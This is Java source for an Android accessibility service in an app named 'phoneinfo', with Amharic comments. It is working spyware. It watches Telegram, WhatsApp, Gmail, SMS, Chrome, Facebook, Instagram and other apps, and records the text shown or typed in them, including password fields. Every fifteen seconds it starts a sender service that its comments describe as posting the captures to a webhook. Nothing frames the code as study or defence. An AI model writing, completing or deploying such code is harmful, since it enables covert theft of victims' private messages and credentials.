package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.os.Build;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.LinkedList;
import java.util.Locale;

public class MyAccessibilityService extends AccessibilityService {

    public static final LinkedList<String> capturedText = new LinkedList<>();
    private static final int MAX_ENTRIES = 500;

    // ሁሉም ወሳኝ apps — ተጨማሪ ከፈለግሽ ጨምሪ
    private static final String[] TARGET_PACKAGES = {
            "org.telegram.messenger",
            "org.telegram.plus",
            "com.whatsapp",
            "com.whatsapp.w4b",
            "com.google.android.gm",           // Gmail
            "com.microsoft.outlook",
            "com.microsoft.office.outlook",
            "com.android.mms",                 // SMS
            "com.google.android.apps.messaging",
            "com.samsung.android.messaging",
            "com.android.chrome",
            "com.android.settings",
            "com.facebook.katana",
            "com.facebook.orca",               // Messenger
            "com.instagram.android"
    };

    private long lastSendMs = 0;
    private static final long SEND_INTERVAL_MS = 15_000; // በየ15 ሰከንድ

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();

        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                | AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED
                | AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.notificationTimeout = 50;
        setServiceInfo(info);

        // ✅ Accessibility ፍቃድ ሲሰጥ service ወዲያው ይነሳ
        startSender();
    }

    private void startSender() {
        try {
            Intent svc = new Intent(this, SenderService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc);
            else startService(svc);
        } catch (Exception e) { /* ignore */ }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        String pkg = event.getPackageName() != null
                ? event.getPackageName().toString() : "";

        boolean isTarget = false;
        for (String t : TARGET_PACKAGES) {
            if (pkg.equals(t)) { isTarget = true; break; }
        }
        if (!isTarget) return;

        StringBuilder sb = new StringBuilder();
        sb.append("[").append(new SimpleDateFormat(
                "HH:mm:ss", Locale.US).format(new Date())).append("] ");
        sb.append(pkg).append(" | ").append(eventTypeName(event));

        CharSequence title = event.getContentDescription();
        if (title != null && title.length() > 0)
            sb.append(" | ").append(title.toString());

        AccessibilityNodeInfo root = event.getSource();
        if (root != null) {
            extractText(root, sb, 0);
            root.recycle();
        }

        String entry = sb.toString();
        synchronized (capturedText) {
            capturedText.addLast(entry);
            while (capturedText.size() > MAX_ENTRIES)
                capturedText.removeFirst();
        }

        // ✅ አዲስ ጽሑፍ ሲገባ በራሱ ወደ webhook ይላክ
        long now = System.currentTimeMillis();
        if (now - lastSendMs > SEND_INTERVAL_MS) {
            lastSendMs = now;
            startSender();
        }
    }

    @Override
    public void onInterrupt() {}

    public static String getLastCaptures(int limit) {
        synchronized (capturedText) {
            if (capturedText.isEmpty()) return null;
            int start = Math.max(0, capturedText.size() - limit);
            StringBuilder sb = new StringBuilder();
            for (int i = start; i < capturedText.size(); i++)
                sb.append(capturedText.get(i)).append("\n");
            return sb.toString();
        }
    }

    private String eventTypeName(AccessibilityEvent event) {
        switch (event.getEventType()) {
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED: return "WINDOW_STATE";
            case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED: return "CONTENT_CHANGED";
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED: return "TEXT_CHANGED";
            default: return "OTHER(" + event.getEventType() + ")";
        }
    }

    private void extractText(AccessibilityNodeInfo node, StringBuilder sb, int depth) {
        if (node == null || depth > 8) return;

        CharSequence text = node.getText();
        if (text != null && text.length() > 0 && text.length() < 200) {
            String line = text.toString().trim();
            if (node.isPassword()) sb.append("\n  🔒 ").append(line);
            else sb.append("\n  > ").append(line);
        }

        int count = node.getChildCount();
        for (int i = 0; i < Math.min(count, 30); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                extractText(child, sb, depth + 1);
                child.recycle();
            }
        }
    }
}
